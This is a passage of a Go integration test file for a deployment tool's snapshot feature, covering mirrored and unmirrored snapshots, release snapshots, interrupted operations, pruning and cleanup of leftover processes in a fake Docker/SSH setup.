// mirrored gives env snapshots: {mirror: true} in the setup's config.
func (s *syncSetup) mirrored(env string) {
	s.t.Helper()
	conf := filepath.Join(s.dot, "config.yaml")
	data := readString(conf)
	if !strings.Contains(data, "\n  "+env+": {}\n") {
		s.t.Fatalf("no %s: {} in the setup's config:\n%s", env, data)
	}
	write(s.t, conf, strings.Replace(data, "\n  "+env+": {}\n", "\n  "+env+": {snapshots: {mirror: true}}\n", 1), 0o644)
}

// Without a mirror (the default): no first pass, the tars written from
// the stopped data, nothing kept beside them; the snapshot restores as
// one taken with a mirror does. A take of it cut before its rename is
// finished by the next; an environment that stops keeping a mirror has
// its old one removed; the server's snapshots: {mirror: false} wins over
// an environment's mirror: true, said; --snapshots says which.
func TestSnapshotNoMirror(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	snaps := filepath.Join(base, "snapshots")
	out, code := s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil || strings.Contains(docker, "-mirror-") || fileExists(filepath.Join(snaps, remote.SnapshotMirror)) {
		t.Fatalf("take (%d), a first pass or a mirror:\n%s\n%s", code, out, docker)
	}
	rest := docker
	for _, want := range []string{"stop db app", "-tar ", "start db app"} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order, the tars while stopped:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}
	if got := strings.Join(tarNames(t, filepath.Join(snaps, m[1], "data", "mnt.storage.tar.zst")), " "); !strings.Contains(got, "storage/file.txt") {
		t.Errorf("storage's tar: %s", got)
	}
	if out, code := s.run(nil, "@prod", "--snapshots"); code != 0 || !strings.Contains(out, "no mirror: a take is down while its tars are written") {
		t.Errorf("--snapshots (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes"); code != 0 || readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")) != "from prod\n" {
		t.Fatalf("restore (%d):\n%s", code, out)
	}

	// Cut after its manifest, before its rename: complete, renamed.
	cut := remote.NextReleaseID(time.Now(), manualSnapshots(snapshotPaths{snaps: snaps}))
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps, m[1]), filepath.Join(snaps, cut+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 || !strings.Contains(out, "finishing snapshot "+cut+", cut off before its rename") || !fileExists(filepath.Join(snaps, cut, remote.SnapshotManifest)) {
		t.Errorf("the cut take not finished (%d):\n%s", code, out)
	}

	// With a mirror, then without: its mirror goes.
	s.mirrored("prod")
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 || !fileExists(filepath.Join(snaps, remote.SnapshotMirror)) {
		t.Fatalf("a take with a mirror (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshots"); code != 0 || !strings.Contains(out, "a mirror of the data is kept beside them") {
		t.Errorf("--snapshots with a mirror (%d):\n%s", code, out)
	}
	server := filepath.Join(filepath.Dir(s.root), "home", "config.yaml")
	write(t, server, readString(server)+"snapshots:\n  mirror: false\n", 0o644)
	out, code = s.run(nil, "@prod", "--snapshot")
	if code != 0 || !strings.Contains(out, "this server keeps no snapshot mirrors") || !strings.Contains(out, "removing the snapshots' mirror") || fileExists(filepath.Join(snaps, remote.SnapshotMirror)) {
		t.Errorf("the server's mirror: false (%d):\n%s", code, out)
	}
}

// snapshotted gives env snapshots: {release: <how>} in the setup's config
// (how a YAML value: true, or {enabled: true, keep: 2}), and a mirror
// when mirror says so.
func (s *syncSetup) snapshotted(env, how string, mirror bool) {
	s.t.Helper()
	conf := filepath.Join(s.dot, "config.yaml")
	data := readString(conf)
	if !strings.Contains(data, "\n  "+env+": {}\n") {
		s.t.Fatalf("no %s: {} in the setup's config:\n%s", env, data)
	}
	write(s.t, conf, strings.Replace(data, "\n  "+env+": {}\n", "\n  "+env+": {snapshots: {release: "+how+", mirror: "+strconv.FormatBool(mirror)+"}}\n", 1), 0o644)
}

// A release with release snapshots on takes one of the release it
// replaces before its switch, with and without a mirror: every service
// with data and its dependents stopped (left stopped for the run step to
// start under the new code), the snapshot belonging to the release
// before, the record clean once the run step ended. A first release
// takes none (a rollback neither: TestReleaseSnapshotScripts).
func TestReleaseSnapshot(t *testing.T) {
	t.Parallel()
	for _, mirror := range []bool{false, true} {
		s := newSyncSetup(t)
		s.snapshotted("prod", "true", mirror)
		s.releaseProd(nil)
		snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
		if left, _ := filepath.Glob(filepath.Join(snaps, "2*")); len(left) > 0 {
			t.Fatalf("mirror %v: a first release took a snapshot: %v", mirror, left)
		}
		a := s.current("prod")
		out, code := s.run(nil, "@prod", "--release")
		docker, _ := s.logs()
		if code != 0 {
			t.Fatalf("mirror %v: the second release (%d):\n%s", mirror, code, out)
		}
		rest := docker
		for _, want := range []string{"stop db app", "-tar"} {
			i := strings.Index(rest, want)
			if i < 0 && !(mirror && want == "-tar") {
				t.Fatalf("mirror %v: missing %q in order:\n%s", mirror, want, docker)
			}
			if i >= 0 {
				rest = rest[i+len(want):]
			}
		}
		if i, j := strings.Index(out, "stopped pass"), strings.Index(out, "current is now"); j < 0 || strings.Contains(out[:j], "starting db and app") {
			t.Errorf("mirror %v: the services started again before the switch, or no switch (%d, %d):\n%s", mirror, i, j, out)
		}
		var rs []releaseSnapshot
		for start := time.Now(); time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
			if rs = releaseSnapshots(snapshotPaths{snaps: snaps}); len(rs) == 1 {
				break
			}
		}
		if len(rs) != 1 || "releases/"+rs[0].release != a {
			t.Fatalf("mirror %v: the release snapshots %+v, want one of %s:\n%s", mirror, rs, a, out)
		}
		if rec := readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")); rec != "" {
			t.Errorf("mirror %v: the record after the run step:\n%s", mirror, rec)
		}
		// The fake's deploy starts nothing: what the snapshot stopped,
		// running before the release, is started once the run step ended,
		// said, never left down unrecorded.
		if stopped := strings.TrimSpace(readString(s.log + ".stopped.shop-prod")); stopped != "" || !strings.Contains(out, "starting db and app: devopsy stopped them before the run step, which left them stopped") {
			t.Errorf("mirror %v: left stopped after the run step: %q\n%s", mirror, stopped, out)
		}
	}
}

// env sets env's YAML in the setup's config (prod: {} by default).
func (s *syncSetup) envConfig(env, yaml string) {
	s.t.Helper()
	conf := filepath.Join(s.dot, "config.yaml")
	data := readString(conf)
	if !strings.Contains(data, "\n  "+env+": {}\n") {
		s.t.Fatalf("no %s: {} in the setup's config:\n%s", env, data)
	}
	write(s.t, conf, strings.Replace(data, "\n  "+env+": {}\n", "\n  "+env+": "+yaml+"\n", 1), 0o644)
}

// A release snapshot skipped with nothing with data, said; refused, before
// anything stops, on a server keeping one release; a release interrupted
// during its stopped pass cancelled, its services started again and no
// half snapshot kept; and pruned once its release is gone.
func TestReleaseSnapshotCases(t *testing.T) {
	t.Parallel()
	t.Run("no data", func(t *testing.T) {
		t.Parallel()
		s := newSyncSetup(t)
		s.snapshotted("prod", "true", false)
		write(t, s.log+".shop-prod", "FAKE_APP=none\nFAKE_DB=none\n", 0o644)
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--release")
		docker, _ := s.logs()
		if code != 0 || !strings.Contains(out, "no release snapshot: no service has data") || strings.Contains(docker, " stop ") {
			t.Errorf("(%d):\n%s\n%s", code, out, docker)
		}
	})
	t.Run("keep 1", func(t *testing.T) {
		t.Parallel()
		s := newSyncSetup(t)
		s.snapshotted("prod", "true", false)
		s.releaseProd(nil)
		server := filepath.Join(filepath.Dir(s.root), "home", "config.yaml")
		write(t, server, readString(server)+"  keep: 1\n", 0o644)
		before := s.current("prod")
		out, code := s.run(nil, "@prod", "--release")
		docker, _ := s.logs()
		if code == 0 || !strings.Contains(out, "this server keeps 1 release") || strings.Contains(docker, " stop ") || s.current("prod") != before {
			t.Errorf("(%d):\n%s\n%s", code, out, docker)
		}
	})
	t.Run("interrupted", func(t *testing.T) {
		t.Parallel()
		s := newSyncSetup(t)
		s.snapshotted("prod", "true", false)
		s.releaseProd(nil)
		before := s.current("prod")
		started := filepath.Join(t.TempDir(), "started")
		outFile, err := os.CreateTemp(t.TempDir(), "out")
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command(binary, "@prod", "--release")
		cmd.Dir = s.project
		cmd.Env = append(append([]string{}, s.env...), "FAKE_SLOW_TAR="+started)
		cmd.Stdin = strings.NewReader("")
		cmd.Stdout, cmd.Stderr = outFile, outFile
		if err := cmd.Start(); err != nil {
			t.Fatal(err)
		}
		for start := time.Now(); !fileExists(started); time.Sleep(50 * time.Millisecond) {
			if time.Since(start) > startWait {
				_ = cmd.Process.Kill()
				t.Fatalf("the stopped pass never started:\n%s", readString(outFile.Name()))
			}
		}
		start := time.Now()
		_ = cmd.Process.Signal(syscall.SIGINT)
		base := filepath.Join(s.root, "shop", "prod")
		// The session gone, the watcher ends the script's process group, which it leads as
		// under sshd: the held tar with it. Released after, should anything still hold it.
		_ = cmd.Wait()
		write(t, started+".go", "", 0o644)
		out := readString(outFile.Name())
		for !strings.Contains(readString(s.log), "start db app") || strings.Contains(readString(filepath.Join(base, ".devopsy-sync.services")), "snapshot ") {
			if time.Since(start) > 15*time.Second {
				t.Fatalf("the services not started again, or their snapshot lines left:\n%s\n%s", out, readString(filepath.Join(base, ".devopsy-sync.services")))
			}
			time.Sleep(100 * time.Millisecond)
		}
		if cmd.ProcessState.ExitCode() == 0 || s.current("prod") != before {
			t.Errorf("not cancelled (%d), current %s (was %s):\n%s", cmd.ProcessState.ExitCode(), s.current("prod"), before, out)
		}
		// A stopped pass that finished first leaves a complete snapshot of the release before,
		// which is right then; a half one never.
		if left, _ := filepath.Glob(filepath.Join(base, "snapshots", "*.tmp")); len(left) > 0 {
			t.Errorf("a half snapshot left: %v", left)
		}
	})
	t.Run("pruned", func(t *testing.T) {
		t.Parallel()
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 2}, snapshots: {release: true}}")
		s.releaseProd(nil)
		snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
		var second string
		for i := range 2 {
			if out, code := s.run(nil, "@prod", "--release"); code != 0 {
				t.Fatalf("release %d (%d):\n%s", i+2, code, out)
			}
			if i == 0 {
				second = s.current("prod")
			}
		}
		// The third release prunes the first: its snapshot goes with it,
		// once the detached tar's pruning ran after the activation.
		var rs []releaseSnapshot
		for start := time.Now(); time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
			if rs = releaseSnapshots(snaps); len(rs) == 1 && "releases/"+rs[0].release == second {
				return
			}
		}
		t.Errorf("release snapshots %+v, want one, of %s", rs, second)
	})
	t.Run("keep all, the data before a failed run step kept", func(t *testing.T) {
		t.Parallel()
		if _, err := os.Stat("/proc/self/cwd"); err != nil {
			t.Skip("waiting for the detached tar reads /proc")
		}
		// A release whose run step fails halfway (a migration gone wrong:
		// the reason for release snapshots, docs/snapshots.md) leaves the data as it
		// wrote it, and the release before restarts on it. Its snapshot is
		// then the only copy of the data before the migration; the release
		// tried again takes another of the same release, of the migrated
		// data, and keep: all must not trade the first for it.
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 5}, snapshots: {release: {enabled: true, keep: all}}}")
		s.releaseProd(nil)
		snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
		if out, code := s.run([]string{"FAKE_FAIL_DEPLOY=1"}, "@prod", "--release"); code == 0 {
			t.Fatalf("a release whose run step fails (%d):\n%s", code, out)
		}
		s.waitReleaseTars()
		before := releaseSnapshots(snaps)
		if len(before) != 1 {
			t.Fatalf("release snapshots after the failed release: %+v", before)
		}
		// What the failed run step wrote, which the release before now runs on.
		write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "half migrated\n", 0o644)
		out, code := s.run(nil, "@prod", "--release")
		if code != 0 {
			t.Fatalf("the release tried again (%d):\n%s", code, out)
		}
		s.waitReleaseTars()
		if !fileExists(filepath.Join(snaps.snaps, before[0].id, remote.SnapshotManifest)) {
			logs, _ := filepath.Glob(filepath.Join(s.root, "shop", "prod", "releases", "*", remote.SnapshotLogFile))
			var said []string
			for _, l := range logs {
				for _, line := range strings.Split(readString(l), "\n") {
					if strings.Contains(line, "removing snapshot "+before[0].id) {
						said = append(said, line)
					}
				}
			}
			t.Errorf("snapshot %s, the only copy of the data before the failed run step wrote it, removed with keep: all (now %+v): %s", before[0].id, releaseSnapshots(snaps), strings.Join(said, "; "))
		}
	})
	t.Run("pruned once off", func(t *testing.T) {
		t.Parallel()
		if _, err := os.Stat("/proc/self/cwd"); err != nil {
			t.Skip("waiting for the detached tar reads /proc")
		}
		// A release snapshot whose release is gone goes at the next
		// pruning, by a holder of the snapshot lock (a take, a removal),
		// whatever removed the release: here releases once release
		// snapshots are off, then a manual take.
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 2}, snapshots: {release: true}}")
		s.releaseProd(nil)
		snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
		if out, code := s.run(nil, "@prod", "--release"); code != 0 {
			t.Fatalf("second release (%d):\n%s", code, out)
		}
		var rs []releaseSnapshot
		for start := time.Now(); time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
			if rs = releaseSnapshots(snaps); len(rs) == 1 {
				break
			}
		}
		if len(rs) != 1 {
			t.Fatalf("release snapshots %+v, want one", rs)
		}
		// Its detached tar's pruning done: it would otherwise prune for
		// the releases below.
		s.waitReleaseTars()
		conf := filepath.Join(s.dot, "config.yaml")
		write(t, conf, strings.Replace(readString(conf), "snapshots: {release: true}", "snapshots: {release: false}", 1), 0o644)
		for i := range 2 {
			if out, code := s.run(nil, "@prod", "--release"); code != 0 {
				t.Fatalf("release %d (%d):\n%s", i+3, code, out)
			}
		}
		if fileExists(filepath.Join(s.root, "shop", "prod", "releases", rs[0].release)) {
			t.Fatalf("release %s not pruned", rs[0].release)
		}
		if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 || !strings.Contains(out, "its release "+rs[0].release+" is gone") {
			t.Fatalf("a take (%d):\n%s", code, out)
		}
		if left := releaseSnapshots(snaps); len(left) > 0 {
			t.Errorf("release snapshots %+v left, their release gone", left)
		}
	})
}

// waitReleaseTars waits until nothing of the setup's server runs: on Linux every process working
// under its release root or carrying the setup's DOCKER_LOG (a release's detached tar, a cancelled
// release's script still settling), by /proc, elsewhere a detached release-tar, by ps -E (its
// environment, the same DOCKER_LOG).
func (s *syncSetup) waitReleaseTars() {
	s.t.Helper()
	for start := time.Now(); ; time.Sleep(100 * time.Millisecond) {
		left := s.serverRuns()
		if left == "" {
			return
		}
		if time.Since(start) > startWait {
			s.t.Fatalf("the setup's server still runs: %s", left)
		}
	}
}

// serverRuns is a process of the setup's server still running, its pid and command, or "": on
// Linux one working under the release root, or one carrying the setup's environment (s.env's
// DOCKER_LOG) wherever it works, since a session's script starts where fakessh ran, the
// operator's checkout, and works there until its cd to its environment, all of a release
// cancelled before it.
func (s *syncSetup) serverRuns() string {
	procs, _ := filepath.Glob("/proc/[0-9]*")
	self := strconv.Itoa(os.Getpid())
	for _, p := range procs {
		if filepath.Base(p) == self {
			continue
		}
		cwd, _ := os.Readlink(filepath.Join(p, "cwd"))
		if cwd != s.root && !strings.HasPrefix(cwd, s.root+"/") {
			env, _ := os.ReadFile(filepath.Join(p, "environ"))
			if !slices.Contains(strings.Split(string(env), "\x00"), "DOCKER_LOG="+s.log) {
				continue
			}
		}
		// A zombie has ended: only its parent's wait is left.
		if stat, _ := os.ReadFile(filepath.Join(p, "stat")); strings.Contains(string(stat), ") Z ") {
			continue
		}
		cmd, _ := os.ReadFile(filepath.Join(p, "cmdline"))
		return filepath.Base(p) + " " + strings.ReplaceAll(string(cmd), "\x00", " ")
	}
	if len(procs) == 0 {
		out, _ := exec.Command("ps", "-E", "-A", "-o", "command=").Output()
		for _, line := range strings.Split(string(out), "\n") {
			if strings.Contains(line, "release-tar") && strings.Contains(line, "DOCKER_LOG="+s.log) {
				return line
			}
		}
	}
	return ""
}

// A test ending while its server still writes under the test's directory (a release's detached
// tar, a cancelled release's script settling) fails its cleanup ("directory not empty") or leaves
// it running into the next: a setup waits for them whatever the test does, on Linux for every
// process working under its release root or carrying its environment.
func TestSetupWaitsForReleaseTars(t *testing.T) {
	t.Parallel()
	outer := t.TempDir()
	started := filepath.Join(outer, "started")
	late := filepath.Join(outer, "late")
	var s *syncSetup
	t.Run("setup", func(t *testing.T) {
		s = newSyncSetup(t)
		s.envConfig("prod", "{snapshots: {release: true, mirror: true}}")
		s.releaseProd(nil)
		if out, code := s.run([]string{"FAKE_SLOW_TAR=" + started}, "@prod", "--release"); code != 0 {
			t.Fatalf("the release (%d):\n%s", code, out)
		}
		waitFile(t, started, "the release's tar", startWait, func() string { return readString(s.log) })
		// Runs before the setup's own cleanups: the tar goes on only as the
		// test ends.
		t.Cleanup(func() { write(t, started+".go", "", 0o644) })
		if runtime.GOOS == "linux" {
			// A script of the server's still settling as the test ends: one working under the
			// release root, its last write a second on, and one still where its session started
			// (a cancelled release's before its cd), the operator's checkout, as fakessh starts
			// sessions there, its last write a second after the first's.
			for i, dir := range []string{filepath.Join(s.root, "shop", "prod"), s.project} {
				script := exec.Command("sh", "-c", "sleep "+strconv.Itoa(i+1)+"; : >"+late+strconv.Itoa(i))
				script.Dir, script.Env = dir, s.env
				if err := script.Start(); err != nil {
					t.Fatal(err)
				}
				go func() { _ = script.Wait() }()
			}
		}
	})
	if left := s.serverRuns(); left != "" {
		t.Errorf("the setup's cleanup left its server running: %s", left)
	}
	for i := range 2 {
		if runtime.GOOS == "linux" && !fileExists(late+strconv.Itoa(i)) {
			t.Errorf("the setup's cleanup went on before its server's script %d ended", i)
		}
	}
}

// childSnapshotted gives dev (prod's child) release snapshots in the
// setup's config.
func (s *syncSetup) childSnapshotted() {
	s.t.Helper()
	conf := filepath.Join(s.dot, "config.yaml")
	data := readString(conf)
	if !strings.Contains(data, "\n  dev: {parent: prod}\n") {
		s.t.Fatalf("no dev: {parent: prod} in the setup's config:\n%s", data)
	}
	write(s.t, conf, strings.Replace(data, "\n  dev: {parent: prod}\n", "\n  dev: {parent: prod, snapshots: {release: true}}\n", 1), 0o644)
}

// A release that syncs with release snapshots on: what the snapshot's
// stopped pass left stopped becomes the release's stop lines at the
// switch, which the sync's finish restores or keeps down. A copy cut
// leaves the child partial, its services down until a sync completes,
// and the record must keep saying so: the next sync's finish go starts
// what the record names before its hook, and nothing started them here
// (the restart of the release before skips a marked environment), the
// sync's own settle included, which takes stop lines for leftovers but
// in their release's activation (remote.HeldStopsEnv): it started
// them under the new code on the old data, before the copy.
func TestReleaseSnapshotSyncPartialKeepsStops(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.childSnapshotted()
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	s.logs()
	dev := filepath.Join(s.root, "shop", "dev")
	out, code := s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--release-sync", "--yes")
	docker, _ := s.logs()
	down := readString(s.log + ".stopped.shop-dev")
	if code == 0 || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(dev, "current", ".devopsy", "compose.yaml")+" stop db app") || !strings.Contains(out, "db and app stay down: the data is partial until a sync completes") || !fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) || !strings.Contains(down, "db\n") || !strings.Contains(down, "app\n") {
		t.Fatalf("a release that syncs, its copy cut after the release snapshot (%d), down: %q:\n%s\n%s", code, down, out, docker)
	}
	for _, line := range strings.Split(docker, "\n") {
		if strings.Contains(line, "shop-dev compose ") && strings.Contains(line, " start ") {
			t.Errorf("the release's stopped services started before its copy: %s\n%s", line, out)
		}
	}
	if rec := readString(filepath.Join(dev, ".devopsy-sync.services")); !strings.Contains(rec, "stop db ") || !strings.Contains(rec, "stop app ") {
		t.Errorf("db and app stay down on the partial copy, and the record no longer says so (nothing would start them before the next sync's finish hook):\n%q", rec)
	}
}

// A release that syncs with release snapshots on, its sync complete or
// aborted before its copy (here the parent's prepare refuses): the
// release snapshot's stopped set, which the switch made the release's
// stop lines, starts again, by the sync's finish or by the restart of
// the release before, and the record names none of it after; no mark.
// TestReleaseSnapshotSyncPartialKeepsStops is the third end, a cut copy.
func TestReleaseSnapshotSyncEnds(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		env  []string
		live bool
	}{
		"complete": {nil, true},
		"aborted":  {[]string{"FAIL_PREPARE=parent"}, false},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.childSnapshotted()
			write(t, filepath.Join(s.dot, "capabilities", "data", "prepare"), "#!/bin/sh\n[ \"${FAIL_PREPARE:-}\" != \"$1\" ] || { echo 'prepare refuses'; exit 3; }\n", 0o755)
			s.releaseProd(nil)
			if out, code := s.run(nil, "@dev", "--release"); code != 0 {
				t.Fatalf("dev's first release (%d):\n%s", code, out)
			}
			before := s.current("dev")
			dev := filepath.Join(s.root, "shop", "dev")
			s.logs()
			out, code := s.run(c.env, "@dev", "--release-sync", "--yes")
			s.waitReleaseTars()
			if docker, _ := s.logs(); !strings.Contains(docker, " stop db app\n") || len(releaseSnapshots(snapshotPaths{snaps: filepath.Join(dev, "snapshots")})) != 1 || !c.live && !strings.Contains(out, "prepare refuses") {
				t.Fatalf("no release snapshot's stopped pass, or no refusal (%d):\n%s\n%s", code, out, docker)
			}
			down := strings.Fields(readString(s.log + ".stopped.shop-dev"))
			rec := readString(filepath.Join(dev, ".devopsy-sync.services"))
			if (code == 0) != c.live || (s.current("dev") != before) != c.live || len(down) > 0 || strings.Contains(rec, "stop ") || strings.Contains(rec, "snapshot ") || fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
				t.Errorf("a release that syncs, %s (%d), current %q (was %q), down %v, record %q:\n%s", name, code, s.current("dev"), before, down, rec, out)
			}
		})
	}
}

// A --no-code restore with release snapshots on, cancelled during the
// snapshot's stopped pass (Ctrl-C, the session gone): the services it
// stopped start again, their snapshot lines go, as a release's do
// (not_live's hook) and a take's. The watcher signals the script alone
// here, as OrbStack's SSH would; under sshd the step sees the signal
// too, but ignores it once its tars are complete, and the shell is what
// starts the services again either way.
func TestRestoreNoCodeInterruptDuringReleaseSnapshot(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.snapshotted("prod", "true", false)
	// One entry, db's: the stopped pass says nothing to the session once
	// its tar started, so it completes whatever became of the session.
	write(t, s.log+".shop-prod", "FAKE_APP=none\n", 0o644)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	s.logs()
	started := filepath.Join(t.TempDir(), "started")
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_SLOW_TAR="+started)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); !fileExists(started); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the stopped pass never started:\n%s", readString(outFile.Name()))
		}
	}
	start := time.Now()
	_ = cmd.Process.Signal(syscall.SIGINT)
	// The tar goes on: the stopped pass ends with db and app down.
	base := filepath.Join(s.root, "shop", "prod")
	goOnOnceGone(t, base, started, func() string { return readString(outFile.Name()) })
	_ = cmd.Wait()
	out = readString(outFile.Name())
	for !strings.Contains(readString(s.log), "start db app") || strings.Contains(readString(filepath.Join(base, ".devopsy-sync.services")), "snapshot ") {
		if time.Since(start) > 15*time.Second {
			t.Fatalf("the services not started again, or their snapshot lines left (down: %q):\n%s\n%s\n%s", readString(s.log+".stopped.shop-prod"), out, readString(filepath.Join(base, ".devopsy-sync.services")), readString(s.log))
		}
		time.Sleep(100 * time.Millisecond)
	}
	if cmd.ProcessState.ExitCode() == 0 || strings.Contains(readString(s.log), "-extract-") {
		t.Errorf("not cancelled (%d), or the data restored:\n%s", cmd.ProcessState.ExitCode(), out)
	}
}

// goOnOnceGone lets the fake's held tars go on (FAKE_SLOW_TAR's started)
// once the watcher in base took the session for gone (its armed file
// .fired, before its signal): the stopped pass completes its tars whatever
// the session does, so the operation is cancelled whenever the signal
// lands; held, each tar waits for the fake's own bound, 20 seconds, and the
// operator's devopsy with it.
func goOnOnceGone(t *testing.T, base, started string, out func() string) {
	t.Helper()
	for start := time.Now(); ; time.Sleep(50 * time.Millisecond) {
		if fired, _ := filepath.Glob(filepath.Join(base, ".devopsy-watch.*.fired")); len(fired) > 0 {
			break
		}
		if time.Since(start) > startWait {
			t.Fatalf("the watcher never took the session for gone:\n%s", out())
		}
	}
	write(t, started+".go", "", 0o644)
}

// A release snapshot's detached tar killed outright (a reboot) leaves
// its <id>.tmp, bookmarked, which only a holder of the snapshot lock
// settles: finished from the mirror when the marker names it, else
// removed with its bookmarks. The next release holds that lock for its
// own snapshot, and an environment with release snapshots alone may
// never see a manual take: it must settle the leftover too, or the .tmp
// and the images its bookmarks keep stay for good, listed INCOMPLETE.
func TestReleaseSnapshotSettlesLeftoverTmp(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: true, mirror: true}}")
	s.releaseProd(nil)
	snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("the second release (%d):\n%s", code, out)
	}
	var rs []releaseSnapshot
	for start := time.Now(); time.Since(start) < startWait && len(rs) != 1; time.Sleep(100 * time.Millisecond) {
		rs = releaseSnapshots(snaps)
	}
	if len(rs) != 1 {
		t.Fatalf("release snapshots after the second release: %+v", rs)
	}
	// A release snapshot's tar killed before its rename, the mirror's
	// marker naming a later one since: nobody's. An id of its own, older,
	// so the next take's id never coincides with it.
	left := "20200101000000"
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps.snaps, rs[0].id), filepath.Join(snaps.snaps, left+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("the third release (%d):\n%s", code, out)
	}
	// Settled by the activation or by its detached tar right after it.
	for start := time.Now(); fileExists(filepath.Join(snaps.snaps, left+".tmp")); time.Sleep(100 * time.Millisecond) {
		if time.Since(start) > 10*time.Second {
			out, _ := s.run(nil, "@prod", "--snapshots")
			t.Fatalf("the cut take's %s.tmp left by the release after it:\n%s", left, out)
		}
	}
	// Its tars end before the test does: they write into its directory.
	s.waitReleaseTars()
}

// A release snapshot's step after the run step judges only what it starts itself (bringBack
// without all): db, which the run step started and runs unhealthy, is no longer devopsy's to
// wait on, so the release ends ok and the record drops its stop lines, as with no release
// snapshot.
func TestReleaseSnapshotLeavesWhatTheRunStepStarted(t *testing.T) {
	t.Parallel()
	s, host := activitySetup(t)
	startFaultsDocker(t, s)
	s.envConfig("prod", "{snapshots: {release: true, mirror: true}}")
	s.releaseProd(nil)
	s.releaseProd(nil)
	s.waitReleaseTars()
	from := len(activityLines(t, host))
	// The run step ups every service; db, running, is unhealthy wherever its health is asked.
	out, code := s.run([]string{"FAKE_DEPLOY_UP=1", "FAKE_DB_UNHEALTHY=shop-prod"}, "@prod", "--release")
	s.waitReleaseTars()
	if down := heldDown(s, "shop-prod"); len(down) > 0 {
		t.Fatalf("the run step left %v stopped, the case is not staged (%d):\n%s", down, code, out)
	}
	end := syncEnd(activityLines(t, host)[from:], activity.KindRelease, "shop/prod")
	rec := readString(filepath.Join(s.root, "shop", "prod", syncState))
	if end == nil || code != 0 || end.Result != activity.ResultOK || strings.Contains(rec, "stop ") {
		t.Errorf("a release whose run step started all its snapshot stopped, db running unhealthy (%d): its end %+v, the record %q; want it ok with nothing recorded, as with no release snapshot: nothing devopsy stopped is stopped, and nothing it can start\n%s", code, end, rec, out)
	}
}

// A release snapshot's detached tar prunes once the activation ended, and
// removing a snapshot frees images: only under the server's image lock,
// exclusive, as every removal of images is (another environment's fetch
// may be bookmarking the same image meanwhile). Held by someone else, the
// pruning waits for it and the snapshot stays; freed, it goes.
func TestReleaseSnapshotPruneHoldsImageLock(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.envConfig("prod", "{releases: {keep: 2}, snapshots: {release: true, mirror: true}}")
	s.releaseProd(nil)
	first := strings.TrimPrefix(s.current("prod"), "releases/")
	snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("the second release (%d):\n%s", code, out)
	}
	var rs []releaseSnapshot
	for start := time.Now(); time.Since(start) < startWait && len(rs) != 1; time.Sleep(100 * time.Millisecond) {
		rs = releaseSnapshots(snaps)
	}
	if len(rs) != 1 || rs[0].release != first {
		t.Fatalf("release snapshots after the second release: %+v, want one of %s", rs, first)
	}
	orphan := filepath.Join(snaps.snaps, rs[0].id)
